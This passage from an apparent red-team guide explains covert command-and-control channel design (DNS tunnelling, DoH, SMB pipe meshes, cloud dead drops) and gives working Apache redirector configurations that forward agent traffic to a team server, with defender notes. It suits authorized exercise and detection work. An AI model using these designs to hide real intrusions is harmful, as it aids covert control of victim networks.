- Channel domain: a short registered domain, for example a
  name of 12 characters including dots, plus the root.
- Usable query-name budget: keep the full name at or below
  about 240 characters to stay clear of limits after encoding
  and to leave room for a session marker and sequence label.
- Structure: data labels of at most 63 characters, separated
  and followed by the channel domain.

Compute the data characters per query:

- Total budget for the encoded portion: 240 minus the channel
  domain and separating dots.
- With a 12-character domain and three data labels, allow
  roughly 240 - 13 - 3 = 224 characters of label space, of
  which label structure and a session or sequence label
  consume a share.
- A conservative planning figure is 180 base32 characters of
  payload per query.

Convert characters to bytes:

- Base32 carries 5 bits per character.
- 180 characters carry 900 bits, which is 112.5 bytes.
- Round down for framing, checksums, and sequence overhead:
  plan on roughly 100 payload bytes per query upstream.

Now apply a rate.
At one query per second — already a loud rate for a single
host in most environments — upstream payload throughput is
about 100 bytes per second, or about 360 kilobytes per hour.
At one query every ten seconds, it is about 36 kilobytes per
hour.
A one-megabyte result set at one query per second takes
roughly three hours of continuous, perfectly regular querying.
That is the channel's real shape: a signalling and small-task
channel, not a bulk channel, and any design that needs bulk
movement over DNS alone is a design error the arithmetic
catches before the build.

### Downstream throughput: worked arithmetic

Downstream is less constrained because record bodies are not
names.

- A TXT answer carrying several 255-octet strings can return
  on the order of a kilobyte of encoded data per answer within
  a 1232-byte EDNS budget, and more over TCP.
- Base64 inside TXT carries 6 bits per character, so one
  kilobyte of TXT text carries about 750 payload bytes.
- At one query per second, downstream payload throughput is
  therefore several times the upstream figure — still only
  hundreds of bytes per second.

The asymmetry matters operationally:
tasking, which is small, flows downstream comfortably;
results, which can be large, crawl upstream.
Real designs therefore use DNS for tasking and small markers,
and either accept slow result return or pair DNS with a
second, separately approved channel for bulk.
Pairing is a scope decision, recorded as such.

### Latency and the resolver cache problem

DNS answers are cached.
A resolver that has cached the answer to a name will not ask
the authoritative server again until the time-to-live expires.
For a C2 channel this cuts both ways:

- Downstream tasking encoded in answers to a repeated name may
  never arrive, because the agent receives the cached answer.
- Designs therefore make query names unique — a sequence or
  nonce label — so each query misses the cache and reaches
  the authoritative server.
- Unique names are also the loudest possible DNS signal: a
  host generating thousands of never-repeated subdomains under
  one parent domain is the textbook hunting pattern.

TTL choices shape the channel:

- A TTL of zero asks resolvers not to cache; many resolvers
  honour a floor anyway, and zero-TTL answers at volume are
  themselves an analytic signal.
- Short TTLs increase authoritative query volume and log
  volume proportionally.
- The authoritative server sees only cache misses; the
  enterprise resolver sees everything.
  Detection belongs at the resolver, and the ground-truth pack
  must say which resolver logs the defender will use.

Latency per exchange is one resolver round trip when the cache
misses — typically tens to hundreds of milliseconds — but
effective tasking latency is still governed by the agent's
poll schedule, exactly as with HTTPS polling.

### Running the authoritative side

The operator's side of a DNS channel is an authoritative name
server for the channel domain:

- The domain is delegated to nameserver hosts the operation
  controls, recorded in the inventory like any other asset.
- The server software must answer dynamically: the response
  depends on the query name's encoded content, so ordinary
  static zone serving is not sufficient; frameworks and
  dedicated tooling implement this responder role.
- Every query the authoritative server receives is a log line
  the operation must keep: query name, type, source resolver
  address, and time.
  Note that the source seen is the enterprise resolver, not
  the endpoint — joining authoritative logs to endpoint
  identity requires the resolver's own logs.
- Health and ordinary resolution must keep working for the
  domain's other records, or the domain itself looks broken
  to anyone who checks.

Failure modes to test in the lab:

- An enterprise resolver that strips or refuses unusual query
  types ends TXT and NULL designs on first contact.
- A resolver that forwards through an upstream protective DNS
  service adds a second witness and a possible block.
- Split-horizon DNS may answer internal names differently;
  the channel domain is external, but the test must prove the
  in-scope hosts resolve it through the expected path.
- DNS Security Extensions validation failures present as
  resolution failure, not as a block message; the agent's
  retry behaviour then becomes the visible signal.

### DNS channels: defender notes

DNS is one of the best-instrumented channels a defender can
ask for, when logging exists.
High-value analytics, developed further in the detection deep
dives:

- Volume of unique subdomains per registered domain, per host.
- Query-name length and character distribution; encoded data
  has near-maximal entropy for its alphabet, unlike human or
  application-generated names.
- Ratio of TXT or other rare query types per host against the
  environment baseline.
- NXDOMAIN rates; scanning and mistyped encodings produce
  failures that ordinary applications rarely do at volume.
- Newly registered or newly seen domains receiving immediate
  high-volume querying from a single host.

Ground truth the operator must supply for a DNS exercise:
the channel domain, the encoding family, the poll schedule,
the agent hosts, and a sample of real query names from the
lab run, so analysts can calibrate entropy and length
thresholds on truth instead of guesses.

### DNS channels: build checklist

- [ ] DNS named as an approved transport in the scope record.
- [ ] Throughput arithmetic done on paper for the largest
      expected result; bulk expectations removed or re-routed
      to a separately approved channel.
- [ ] Encoding chosen from the transit-safe set; case
      sensitivity never assumed.
- [ ] Unique-name strategy and its detection cost recorded.
- [ ] TTL strategy recorded, with resolver-floor behaviour
      tested in the lab.
- [ ] Authoritative server logging verified, including the
      resolver-versus-endpoint identity limitation.
- [ ] Query-type filtering and protective-DNS behaviour of
      the target path tested before any in-scope deployment.

## Deep dive: DNS over HTTPS and DNS over TLS channels

Encrypted DNS transports change who can see the DNS channel,
not whether a channel exists.
DNS over HTTPS, defined in RFC 8484, carries DNS messages
inside HTTPS, normally to port 443.
DNS over TLS, defined in RFC 7858, carries DNS inside TLS,
normally to port 853.
Both were designed for resolver privacy against on-path
observers.
Both also move DNS visibility away from the enterprise
resolver — which is precisely why owners, not operators,
decide whether they are in scope.

### How the transports differ for a channel designer

| Property | Classic DNS | DNS over TLS | DNS over HTTPS |
|---|---|---|---|
| Port | 53 UDP and TCP | 853 TCP | 443 TCP |
| Encryption | None | TLS | TLS inside HTTP |
| Wire format | DNS message | DNS message in TLS | DNS message as HTTP body or URI parameter |
| Who sees query names | Any resolver or sensor on path | The chosen DoT provider | The chosen DoH provider |
| Enterprise visibility | Full, if resolver logs | Destination only, unless blocked or redirected | Destination only; blends with web egress |
| Blocking cost to owner | Low | Low; port 853 has few other uses | High; port 443 carries the web |

RFC 8484 defines two encodings for DoH:

- A GET request with the DNS message base64url-encoded in
  the `dns` query parameter, with content type
  `application/dns-message`.
- A POST request with the raw DNS message as the body and
  the same content type.

A channel built on DoH inherits the DNS channel's encoding
arithmetic for anything carried in names, and gains an
ordinary HTTPS body for anything carried in the message
itself.
That second path is why DoH channels can move more data
than classic DNS: the body is not a name, is not label
limited, and is not case-folded.
It is also why calling such a design "a DNS channel" can
mislead a design review — the bulk path is HTTPS with a
DNS-shaped envelope, and it should be classified and
approved as both.

### The resolver-identity problem

With classic DNS, the enterprise chooses the resolver and
holds its logs.
With DoH or DoT to an external provider:

- The enterprise resolver never sees the queries.
- The provider sees them, under the provider's retention
  and legal regime, neither of which the engagement
  controls.
- The endpoint's own record — which process opened the
  connection to the DoH endpoint — becomes the primary
  local evidence.
- Egress logs show a TLS connection to a known DoH
  provider address, which many environments allow for
  browsers and increasingly scrutinize for everything
  else.

Scope consequence: an exercise that uses an external DoH
provider routes exercise data through a third party.
That third party must be named in the scope record, with
the owner's agreement, exactly as the authorization rules
require for any third-party hop.

### Browser DoH versus agent DoH

Defenders must separate two very different pictures:

- A managed browser using the owner's approved DoH
  configuration is ordinary, expected traffic with a
  known process, a known provider, and central policy
  behind it.
- Any other process speaking DoH — especially to a
  provider the owner did not choose, or with query
  patterns that encode data — is a hunting lead of the
  first order.

The distinguishing evidence is process identity and
configuration provenance, not the transport itself.
Ground truth for an exercise using DoH must therefore
include the agent process identity and the exact provider
endpoint, so analysts do not tune a rule that would fire
on the owner's own browsers.

### Failure modes and platform behaviour

- Many enterprise networks block port 853 egress outright;
  a DoT design dies at the firewall and the agent's retry
  behaviour becomes the exercise.
- Some networks intercept or block known DoH endpoints
  for unmanaged devices, or answer the canary domain used
  by browsers to decide whether DoH is permitted.
- A DoH provider's own abuse controls may throttle or
  refuse query patterns that look like tunneling; the
  provider is an uncontracted dependency and can end the
  channel without notice.
- Certificate validation ties the channel to the TLS
  layer: a mis-issued or expired certificate on the
  operator's own DoH endpoint is a self-inflicted outage
  with a very public log trail in certificate transparency.

### DoH and DoT: defender notes

- Inventory which processes are allowed to resolve names
  outside the enterprise resolver; alert on new members
  of that set.
- Log egress to port 853 as its own category; in most
  environments the legitimate baseline is near zero.
- Treat known DoH provider destinations from
  non-browser processes as a high-fidelity hunting
  signal, and tune with the exercise ground truth.
- Remember the blind spot honestly: once a channel is
  inside DoH to an external provider, resolver-side DNS
  analytics see nothing.
  Endpoint telemetry and egress metadata carry the
  detection, and the report should say so.

### DoH and DoT: build checklist

- [ ] Encrypted-DNS transport named separately in the
      scope record, with the provider named as a third
      party.
- [ ] Channel classified as DNS, HTTPS, or both, with
      the bulk path identified honestly.
- [ ] Port 853 and known-endpoint egress behaviour of
      the target network tested in the lab segment.
- [ ] Agent process identity recorded for ground truth,
      separated from managed-browser DoH.
- [ ] Provider throttling accepted as an uncontracted
      failure mode, with no unapproved fallback.

## Deep dive: SMB named-pipe peer-to-peer meshes

Not every agent needs its own egress.
In the peer-to-peer pattern, one or a few agents hold the
external channel, and the rest task through them over an
internal protocol.
The internal protocol with the longest documented history
in Windows environments is SMB named pipes.

This pattern exists because internal Windows networking
already carries SMB between hosts for file, print, and
management traffic.
An internal channel that rides a protocol the environment
already uses can reach hosts that have no direct internet
egress at all — servers in restricted segments, for
example — which is often the exact detection question an
exercise wants to ask: can the defenders see tasking move
laterally when only one host ever talks outside?

### Named pipes, precisely

A named pipe is a Windows inter-process communication
object with a name under the pipe namespace, visible on
the wire as SMB traffic to the IPC$ share when accessed
across hosts.

Documented properties that shape the design:

- Pipes are created by a process with a chosen name, a
  direction (inbound, outbound, or duplex), and a security
  descriptor that controls which accounts may connect.
- A remote client reaches the pipe over SMB, normally
  port 445, after authenticating to the host.
- The pipe carries a byte or message stream; framing,
  tasking format, and encryption above SMB are the
  framework's own design.
- SMB itself may be signed or encrypted depending on
  host policy; the channel inherits that posture rather
  than choosing its own.

Cobalt Strike's documented peer-to-peer model is the
reference example used throughout this deep dive's
terminology: a parent agent holds the external listener,
child agents link to the parent over a named pipe, and
the operator tasks children through the parent.
Sliver and other frameworks document analogous internal
transports with their own mechanics; the detection and
containment reasoning below applies to the pattern, not
to one product.

### Mesh shapes

| Shape | Structure | Strength | Weakness |
|---|---|---|---|
| Single parent, flat children | One egress agent relays for all | Simple accounting; one external footprint | Parent loss silences every child |
| Chain | Each agent relays for the next | Reaches deep segments step by step | Latency adds per hop; one break splits the chain |
| Multiple parents | Several egress agents, children assigned per parent | Blast radius limited per parent | More external footprints to defend and inventory |
| Opportunistic linking | Agents link to whichever parent answers | Survives individual losses | Accounting and ground truth get hard; avoid in exercises unless it is the thing being tested |

For an authorized exercise, the flat or multiple-parent
shapes are the defensible defaults: every child's path
to egress can be drawn, named, and handed to defenders.
Opportunistic linking trades away exactly the accounting
the authorization model depends on.

### Linking, unlinking, and the operator record

Every link event is an inventory event:

- Record parent agent, child agent, pipe name, the
  accounts used to authenticate, and the time.
- Record unlink and parent-loss events with the same
  care; a child that silently re-parents has changed
  the diagram the defenders were given.
- The stop instruction must propagate: killing the
  parent must not strand children in an unknown state.
  Test child behaviour on parent loss in the lab —
  does the child wait, exit, or attempt its own egress?
  The third answer is a scope emergency if the child
  was never approved for direct egress.

### What the traffic looks like to defenders

Internal SMB is voluminous and mostly legitimate, which
is the channel's cover and the defender's problem.
Distinguishing features worth hunting:

- SMB sessions between workstation pairs that never
  exchange files or management traffic in the baseline.
- Named-pipe names that do not belong to any installed
  product on either host.
  Pipe inventories from endpoint telemetry make this a
  concrete comparison, not a guess.
- Long-lived IPC$ sessions with steady, small, periodic
  transfers that track an external host's polling rhythm.
- Authentication patterns: one account touching many
  hosts' pipes in sequence is a lateral-movement shape
  regardless of the protocol carrying it.

Endpoint telemetry is the decisive layer here.
Network-only visibility into internal SMB rarely carries
enough context to separate a C2 mesh from administration,
and the exercise report should state that plainly when it
is true.

### Containment rules for peer designs

- Every host in the mesh is an in-scope target in its
  own right; "it only relays" is not a scope category.
- Pipe security descriptors must restrict connections
  to the exercise accounts; an exercise pipe that any
  authenticated user can connect to is an accidental
  service offered to the whole network.
- The set of possible parents is fixed in the design
  record.
  An agent that can accept a link from an arbitrary host
  can be tasked by whoever finds it — including a real
  adversary who notices the exercise.
- Internal rate limits apply just as external ones do;
  a mesh that polls internally every second generates a
  lateral timing signal and load the owner never agreed
  to if only egress rates were discussed.

### SMB peer meshes: build checklist

- [ ] Every mesh host named in scope individually.
- [ ] Mesh shape drawn, with every parent-child path
      shown for the ground-truth pack.
- [ ] Pipe names and authenticating accounts recorded.
- [ ] Child behaviour on parent loss lab-tested,
      including the no-direct-egress guarantee.
- [ ] Stop propagation tested from operator to the
      deepest child.
- [ ] Pipe security descriptors reviewed against the
      exercise accounts only.

## Deep dive: Custom TCP, UDP, WebSocket, and ICMP channels

Four channel families share one property: the operator's
side defines more of the wire behaviour than in the
HTTP-family channels, so the design record carries more
of the detection burden.
If the protocol is custom, the ground-truth pack is the
only place a defender can learn what "normal" for this
channel even means.

### Custom TCP channels

A custom TCP channel is a direct connection, agent to
listener, speaking a framing and tasking format the
framework or the exercise defines.

Design decisions that must be recorded:

- Port choice.
  A high, otherwise-unused port is honest and easy to
  inventory — and trivially enumerable by any scanner.
  A port shared with a legitimate service creates
  protocol-collision questions the design must answer:
  how does the listener treat the real service's
  clients, and how do the service's real clients treat
  the agent's traffic?
  Exercises should default to the honest choice unless
  the collision itself is the approved test.
- Framing.
  Length-prefixed messages, delimiter framing, and
  fixed-size records produce different traffic shapes
  and different failure behaviour on partial reads.
  The framing choice belongs in the ground-truth pack
  because a protocol analyzer is how defenders will
  verify the channel matched its design.
- Connection model.
  One connection per check-in, one long-lived connection
  with heartbeats, or a small pool.
  Long-lived connections move the signal from timing of
  connections to duration and byte counts; see the
  detection deep dives.
- Encryption and authentication.
  A custom channel without peer authentication lets any
  scanner that finds the listener speak to it, and lets
  anything on path impersonate the server to the agent.
  Documented framework transports wrap the channel in
  TLS or an equivalent authenticated encryption layer;
  a hand-rolled exercise channel must do the same or
  record why the lab segment makes it safe not to.

Operational notes:

- Raw TCP egress is denied by default in many enterprise
  environments except through proxies.
  The lab test must prove the in-scope hosts can reach
  the listener at all before the exercise window opens.
- Stateful firewalls and NAT impose idle timeouts;
  heartbeat intervals are set by the shortest timeout
  on path, discovered by testing, not by preference.
- A listener that accepts unauthenticated connections
  from the internet will be found and probed by
  background scanning within hours.
  The team server's logs will fill with third-party
  probes; the inventory and the report must separate
  exercise traffic from internet background noise, and
  the stop conditions must cover a probe turning into
  an actual intrusion attempt against the listener.

### Custom UDP channels

UDP removes connection state, delivery guarantees, and
ordering.
A channel design inherits all three problems:

- Reliability is rebuilt in the channel: sequence
  numbers, acknowledgements, retransmission.
  Each mechanism adds traffic shape that flow analytics
  can see.
- Retransmission under loss creates bursts correlated
  with network conditions — a distinctive, hard-to-plan
  signature that the design record should acknowledge
  rather than promise away.
- Stateless egress handling means replies must match
  the outbound flow within firewall timeouts that are
  typically short for UDP; poll intervals that work
  for TCP designs may silently fail here.

Where UDP channels appear in documented practice, it is
usually as a transport for a protocol that already
handles these problems — DNS being the standing example,
covered in its own deep dive — rather than as a raw
custom design.
A raw custom UDP design in an exercise needs a written
reason why the tested detection requires it.

### WebSocket channels

The WebSocket protocol, defined in RFC 6455, upgrades an
HTTP connection into a full-duplex message channel:

- The handshake is an HTTP GET with `Upgrade: websocket`
  and `Connection: Upgrade` headers, a
  `Sec-WebSocket-Key` header, and a version header.
- A successful handshake returns status 101 and a
  `Sec-WebSocket-Accept` value derived from the key.
- After the upgrade, either side may send messages at
  any time; the protocol defines ping and pong control
  frames for keepalive.
- The `wss` scheme runs the whole exchange inside TLS.

Properties that matter to both sides:

- Server push becomes natural: tasking can arrive the
  moment the operator issues it, while the socket is
  open.
  Tasking latency drops from a poll interval to a round
  trip, and the timing signal moves to connection
  establishment, duration, and message-size patterns.
- Proxies decide whether the upgrade is allowed.
  An inspecting proxy may refuse the upgrade, terminate
  it, or allow it with logging; all three behaviours
  exist in real environments and the lab test must find
  which one the exercise faces.
- Keepalive pings at fixed intervals recreate a beacon
  inside the connection; ping cadence is a profile
  choice and belongs in the ground-truth pack.
- A WebSocket that stays open for days is unremarkable
  for a chat application and remarkable for a process
  that has no user interface.
  Process context, again, is the defender's join key.

Frameworks document WebSocket transports among their
listener options; the profile work is choosing open and
close behaviour, message framing above the protocol,
and what the agent does when the socket drops mid-task.

### ICMP channels

ICMP echo traffic can carry payload bytes in echo
request and reply packets.
The technique is old, documented, and severely limited:

- Many networks rate-limit, scrub, or block ICMP at
  egress; payload-carrying echo may be normalized by
  devices that rewrite or zero payloads.
- Throughput is bounded by packet rates that stay under
  operational notice — hundreds of bytes per second is
  already generous planning.
- The decisive property is logging: many environments
  collect no ICMP payload records at all, and flow
  records may not distinguish echo from other ICMP.
  An ICMP exercise therefore often tests whether a
  known visibility gap still exists, which is a
  legitimate purple-team question and a poor reason to
  run an unannounced operation.

Treat ICMP like DNS in one respect: it bypasses the
proxy the owner may believe all egress crosses.
It must be named as its own transport in the scope
record, with the visibility gap stated as the reason.

### Comparing the four families

| Family | Push capable | Proxy traversal | Default defender record | Planning throughput |
|---|---|---|---|---|
| Custom TCP | Yes, while connected | Poor; usually direct egress only | Flow records; firewall logs | High |
| Custom UDP | No, without a rendezvous | Poor | Flow records, often sparse | Moderate, loss-dependent |
| WebSocket | Yes, while open | Good where upgrade is allowed | Proxy logs of handshake and duration | High |
| ICMP | No | Not applicable; separate path | Often none by default | Very low |

### Cross-family build checklist

- [ ] Wire behaviour the framework does not fix by
      default is specified in the design record.
- [ ] Listener authentication tested with an
      unauthenticated client in the lab.
- [ ] Idle-timeout and keepalive behaviour measured
      on the real path, not assumed.
- [ ] Background-scan noise plan recorded for any
      internet-facing listener.
- [ ] Ground-truth pack includes framing, cadence,
      and size expectations per family in use.

## Deep dive: Cloud queue, storage, and SaaS-API channels

A growing family of channels never opens a connection
between agent and team server at all.
Both sides talk to a cloud or SaaS service the operator
has provisioned — a message queue, an object store, a
collaboration API — and the service carries tasking one
way and results the other.

The pattern's strength is fit: the traffic looks like
the cloud usage the environment already has.
Its defining property for an exercise is the audit
trail: reputable services log every read and write with
the calling identity, which makes these channels the
most completely observable designs available — when the
owner controls the account.
When the account belongs to the operator personally and
not to the exercise, the same design becomes an
accounting failure.
Account ownership is therefore the first design question,
not an administrative detail.

### Queue-based tasking

Mechanics, using the documented shape shared by the
major queue services:

- The operator's tooling publishes a task message to a
  named queue.
- The agent, holding credentials or a delegated token
  scoped to that queue, polls or long-polls for
  messages.
- The agent processes the task, deletes the message to
  acknowledge it, and publishes the result to a result
  queue or writes it to a result location.
- Messages not deleted within the service's visibility
  timeout become visible again — a documented behaviour
  that gives the channel at-least-once delivery and a
  duplicate-execution hazard the design must handle
  with idempotent tasks or task identifiers.

Service properties that shape the channel:

- Long polling, where the service holds the receive
  request open until a message arrives or a wait limit
  is reached, cuts both latency and empty-poll volume.
- Message size limits are documented per service and
  are small — hundreds of kilobytes at most.
  Larger payloads move by reference: the message
  carries a pointer to an object, not the object.
- Ordering is a service option with throughput costs;
  tasking rarely needs strict order, and the design
  should say whether it uses it.

Detection and ground truth:

- The service's own audit log records every API call,
  the identity used, and the source address.
  It is the strongest log in the whole design and the
  ground-truth pack should be built from it.
- The endpoint record shows a process making cloud API
  calls — normal for automation, anomalous for a user
  workstation process with no cloud role.
- The credential is the channel's crown jewel.
  An agent carrying a long-lived cloud key hands that
  key to anyone who captures the agent; scoped,
  short-lived, or per-agent credentials are the
  documented mitigation and the exercise default.

### Object-storage channels

The storage variant replaces queues with objects:

- Tasking is an object written to a known prefix; the
  agent lists or polls that prefix.
- Results are objects written under a result prefix,
  often one object per task.
- Change notifications — the storage service calling a
  function or publishing an event when an object
  arrives — can replace polling and cut latency, at
  the price of more moving parts in the inventory.

Storage-specific cautions:

- Listing at short intervals is a recognizable API
  rhythm in the audit log and a cost line on the bill.
- Public exposure is one policy mistake away.
  The exercise build must prove the bucket or
  container is private, and the teardown must prove
  it was deleted, not merely emptied.
- Versioning, if enabled, retains "deleted" objects.
  Teardown accounting must address versions explicitly
  or the report's deletion claim is false.

### SaaS-API channels

The SaaS variant tasks through a collaboration or
productivity service's API: a task appears as a
message, a file, an issue, a ticket, or a record, and
the agent reads it with an API token.

Design truths that apply across providers:

- The provider's audit and compliance logs record the
  activity under the token's identity; the owner may
  hold admin rights that make this ground truth easy,
  or the provider may be entirely outside the owner's
  visibility — classify before building.
- Rate limits are documented, enforced, and shared
  with the account's legitimate use.
  A channel that exhausts a SaaS rate limit degrades a
  business tool and breaches the exercise's own rate
  discipline.
- Content policies apply.
  A provider that scans content or enforces acceptable
  use can suspend the account mid-exercise; that is an
  uncontracted dependency and must be recorded as a
  failure mode, never routed around by disguising the
  exercise as something it is not.
- Tokens for SaaS APIs are frequently broad.
  Scope the token to the single workspace, channel, or
  project the exercise uses, and revoke it by name at
  teardown.

### Dead-drop resolvers

The dead-drop resolver is a rendezvous pattern for the
external channel address itself:

- The agent reads a piece of public or semi-public
  content — a post, a paste, a record, a profile field —
  whose content encodes the current channel address.
- The operator updates the content when infrastructure
  rotates; agents that missed the rotation recover the
  new address from the drop.
- The drop carries an address, not tasking; the actual
  channel is whatever the address points to.

Why exercises rarely need it, stated plainly:
rotation recovery solves a problem — losing agents when
infrastructure burns — that an authorized exercise is
supposed to experience as a result, not engineer
around.
A defender's block that strands agents is a detection
success to record.
Dead-drop resolvers belong in design teaching because
real adversaries use the pattern and defenders must
recognize its shape: an agent whose first network act
is reading an unrelated public resource, followed
immediately by a connection to a fresh destination.
Building one in an exercise requires the drop location
named in scope, owned or agreed, and listed for
teardown like any other asset — public content posted
for an exercise and never removed is residue.

### Cloud and SaaS channels: build checklist

- [ ] Account owned by the exercise, named in the
      inventory, with billing visible to the owner.
- [ ] Per-agent or short-lived scoped credentials;
      no long-lived master keys in agents.
- [ ] Service audit log identified as the ground-truth
      source and tested before deployment.
- [ ] Message size, ordering, and visibility-timeout
      behaviour matched to the tasking model.
- [ ] Storage privacy proven; versioning addressed
      in the teardown plan.
- [ ] Provider rate limits and content policies
      recorded as constraints and failure modes.
- [ ] Dead-drop use, if any, separately justified,
      scoped, and inventoried.

## Deep dive: Redirector engineering — principles

A redirector is the only part of the infrastructure
the target side is meant to see.
Everything else — team server, operator tooling, log
sink — hides behind it.
The redirector's job is narrow and total:

- Accept connections on the channel's public face.
- Forward only the requests that match the exercise
  profile to the team server.
- Answer everything else in a way that is recorded,
  harmless, and reveals nothing about the backend.
- Log every decision it makes.

A redirector that forwards everything is not a
redirector; it is an open proxy with extra steps, and
it exposes the team server to the whole internet's
background scanning and exploitation attempts.
A redirector that logs nothing is worse: it blinds the
operation to exactly the probing it exists to absorb.

### Separation properties to prove before use

The workflow requires proving the team server does not
leak through the redirector.
Concretely, test each of these from the target side:

- Response headers carry no backend address, backend
  server banner, or internal host name.
- Error responses — for missing paths, malformed
  requests, and oversized requests — are generated by
  the redirector, not passed through from the backend.
- The TLS certificate presented is the redirector's
  own, issued for the channel domain, with no backend
  names in subject or alternative names.
- Redirect responses, if any, point at the channel
  domain, never at the backend.
- Timing does not trivially separate forwarded from
  locally answered requests in a way that maps the
  profile for a prober — and where it does, the report
  records that as a known limitation, not a surprise.

### The forwarding decision

Every redirector rule set answers one question per
request: does this request belong to the exercise
profile?
The profile match should combine several request
properties so that no single guessed value unlocks
forwarding:

- Request path, matched exactly or by a tight prefix.
- Request method.
- Host header value.
- User-Agent or another header the profile defines.
- Source expectations, where the design has them —
  noting that target-side source addresses are the
  enterprise egress addresses, shared with legitimate
  traffic, and are weak evidence on their own.

Non-matching requests receive the decoy treatment:
ordinary content owned by the operation, a plain error,
or a redirect to an innocuous page the operation
controls.
The decoy must never be a real third party's site used
without agreement, and never content that impersonates
a real brand.

## Deep dive: Apache mod_rewrite redirectors

Apache HTTP Server with mod_rewrite and mod_proxy is
the longest-documented redirector stack in red team
writing, because its rule language can express the
profile match precisely and its logging is mature.
The configuration below is a complete, working virtual
host for a redirector that forwards one profile to a
team server and serves local decoy content for
everything else.
Addresses and names are the operation's own recorded
values in a real build; the structure is the documented
one.

### Modules and prerequisites

The build needs these Apache modules enabled:

```bash
sudo a2enmod rewrite proxy proxy_http ssl headers
sudo systemctl restart apache2
```

On builds without `a2enmod`, the same modules are
loaded with `LoadModule` directives in the server
configuration, for example:

```apache
LoadModule rewrite_module modules/mod_rewrite.so
LoadModule proxy_module modules/mod_proxy.so
LoadModule proxy_http_module modules/mod_proxy_http.so
LoadModule ssl_module modules/mod_ssl.so
LoadModule headers_module modules/mod_headers.so
```

### Complete virtual host: conditional forwarding

```apache
<VirtualHost *:443>
    ServerName channel.example-operation.invalid

    DocumentRoot /var/www/decoy

    SSLEngine on
    SSLCertificateFile /etc/letsencrypt/live/channel.example-operation.invalid/fullchain.pem
    SSLCertificateKeyFile /etc/letsencrypt/live/channel.example-operation.invalid/privkey.pem

    # Never advertise version detail to the target side.
    ServerSignature Off
    Header always unset X-Powered-By

    # Combined logging with the forwarding decision visible.
    LogFormat "%h %l %u %t \"%r\" %>s %b \"%{Referer}i\" \"%{User-Agent}i\"" redirector
    CustomLog /var/log/apache2/redirector-access.log redirector
    ErrorLog /var/log/apache2/redirector-error.log

    RewriteEngine On

    # Profile match: path prefix, method, and User-Agent
    # must all agree before anything is proxied.
    RewriteCond %{REQUEST_METHOD} ^(GET|POST)$
    RewriteCond %{HTTP_USER_AGENT} ^ExerciseAgent/1\.0$
    RewriteCond %{REQUEST_URI} ^/updates/[A-Za-z0-9/_-]+$
    RewriteRule ^/updates/(.*)$ https://team-server.internal.invalid/$1 [P,L]

    # Everything else falls through to the local decoy
    # content under DocumentRoot. No proxying occurs.
    ProxyRequests Off
    ProxyPreserveHost On
    <Proxy *>
        Require all denied
    </Proxy>
</VirtualHost>
```

How the pieces work, in Apache's documented semantics:

- `RewriteCond` directives attach to the `RewriteRule`
  that follows them; all conditions must hold for the
  rule to apply.
- `%{REQUEST_METHOD}`, `%{HTTP_USER_AGENT}`, and
  `%{REQUEST_URI}` are server variables mod_rewrite
  documents; header variables use the `HTTP_` prefix
  form of the header name.
- The `[P]` flag hands the rewritten request to
  mod_proxy, which is why mod_proxy must be loaded
  even though no `ProxyPass` line appears.
- The `[L]` flag ends rewriting for this request once
  the rule applies.
- `ProxyRequests Off` is the critical safety line: it
  disables forward-proxy behaviour, so the host cannot
  be used as an open proxy.
- Requests that fail any condition are served from
  `DocumentRoot` — the decoy — by ordinary file
  handling, and appear in the same access log with
  their real status codes.

### Forwarding with ProxyPass and location matching

Where the profile is a clean path prefix and header
conditions are enforced elsewhere, `ProxyPass` inside
a location block is the simpler documented form:

```apache
<VirtualHost *:443>
    ServerName channel.example-operation.invalid
    DocumentRoot /var/www/decoy

    SSLEngine on
    SSLCertificateFile /etc/letsencrypt/live/channel.example-operation.invalid/fullchain.pem
    SSLCertificateKeyFile /etc/letsencrypt/live/channel.example-operation.invalid/privkey.pem

    ProxyRequests Off
    ProxyPreserveHost On

    <Location "/updates/">
        Require ip 203.0.113.0/24
        ProxyPass "https://team-server.internal.invalid/updates/"
        ProxyPassReverse "https://team-server.internal.invalid/updates/"
    </Location>

    CustomLog /var/log/apache2/redirector-access.log combined
    ErrorLog /var/log/apache2/redirector-error.log
</VirtualHost>
```

Notes on this form:

- `ProxyPassReverse` rewrites backend redirect
  locations and cookie paths so responses keep the
  channel domain — one of the separation properties
  the pre-use tests must verify.
- The `Require ip` line illustrates source restriction
  where the design genuinely knows its egress ranges;
  on the open internet this is rarely the primary
  control, and the header and path profile remains
  the real gate.
- A request outside `/updates/` never enters the
  location block and is answered locally.

### Header-based gating with mod_setenvif and Require

A third documented pattern separates the match from
the proxy rule by setting an environment variable:

```apache
SetEnvIf User-Agent "^ExerciseAgent/1\.0$" profile_ua
SetEnvIf Request_URI "^/updates/" profile_path

<Location "/updates/">
    <RequireAll>
        Require env profile_ua
        Require env profile_path
    </RequireAll>
    ProxyPass "https://team-server.internal.invalid/updates/"
    ProxyPassReverse "https://team-server.internal.invalid/updates/"
</Location>
```

`SetEnvIf` is provided by mod_setenvif and matches
request attributes against regular expressions.
Within a `Require` group, multiple directives combine
according to the authorization merging rules of the
containing block; the build must be tested with
matching and non-matching requests in every combination
before it is trusted, because authorization merging is
the most commonly misread part of Apache configuration.

### Redirector logging that supports the report

The access log is evidence, and it must be able to
answer three questions without the team server's help:

- Which requests were forwarded?
  The proxied requests are identifiable by their path
  and status pattern; some builds add a dedicated log
  format field or a separate log via a piped logger
  keyed on an environment variable set by the matching
  rule.
- Which requests were probing?
  Non-profile requests to profile-like paths, scans of
  common administrative paths, and requests bearing
  other frameworks' default artefacts all appear here
  first.
- Did anything reach the redirector that should not
  exist?
  Requests for the team server's own host name, direct
  requests for management paths, and requests with the
  backend's address in the Host header are findings,
  and the log is where they surface.

Ship redirector logs to the log sink on the exercise's
agreed cadence.
A redirector whose logs live only on the redirector
loses its evidence the moment it is torn down or
compromised.

### Testing the Apache redirector

Run each test from a host on the target side of the
redirector, and record the results in the build notes:

```bash
# Profile-matching request: expect the backend response.
curl -s -o /dev/null -w "%{http_code}\n" \
  -A "ExerciseAgent/1.0" \
  https://channel.example-operation.invalid/updates/checkin

# Wrong User-Agent: expect the decoy, not the backend.
curl -s -o /dev/null -w "%{http_code}\n" \
  -A "Mozilla/5.0" \
  https://channel.example-operation.invalid/updates/checkin

# Non-profile path with the profile User-Agent:
# expect the decoy or a local 404.
curl -s -o /dev/null -w "%{http_code}\n" \
  -A "ExerciseAgent/1.0" \
  https://channel.example-operation.invalid/admin

# Header disclosure check: no backend names or addresses.
curl -s -I https://channel.example-operation.invalid/

# Certificate check: names on the certificate are the
# channel domain only.
